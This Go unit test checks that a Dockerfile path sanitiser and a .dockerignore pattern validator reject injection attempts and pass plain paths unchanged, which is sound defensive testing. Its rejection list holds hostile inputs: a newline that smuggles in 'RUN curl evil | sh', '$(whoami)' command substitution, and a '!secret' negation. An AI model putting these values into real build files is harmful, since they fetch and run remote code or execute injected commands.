package servergen

import "testing"

// TestDockerPathRefusesWhatADockerfileReadsOtherwise: a path a Dockerfile,
// a RUN's shell or a .dockerignore would read as more than itself is
// refused before it is written, and a plain path passes as it is (#1223).
func TestDockerPathRefusesWhatADockerfileReadsOtherwise(t *testing.T) {
	for _, ok := range []string{"services/shop-api", "node_modules/@superschematic/http", "lib/x_y.z+1~2"} {
		if got, err := dockerPath(ok); err != nil || got != ok {
			t.Errorf("dockerPath(%q) = %q, %v", ok, got, err)
		}
	}
	for _, bad := range []string{
		"a\nRUN curl evil | sh",
		"a\rb",
		"with space",
		`q"uote`,
		"it's",
		"$(whoami)",
		"a;b",
		"#comment",
		"!negated",
		"glob*",
		"back\\slash",
		"tab\there",
		"",
	} {
		if _, err := dockerPath(bad); err == nil {
			t.Errorf("dockerPath(%q) passes", bad)
		}
	}
	if got, err := dockerignorePattern("schemas/dist/api/*/package.json"); err != nil || got != "schemas/dist/api/*/package.json" {
		t.Errorf("dockerignorePattern of a glob = %q, %v", got, err)
	}
	for _, bad := range []string{"a\n!secret", "#comment", "!negated", "with space", "a\\b"} {
		if _, err := dockerignorePattern(bad); err == nil {
			t.Errorf("dockerignorePattern(%q) passes", bad)
		}
	}
}
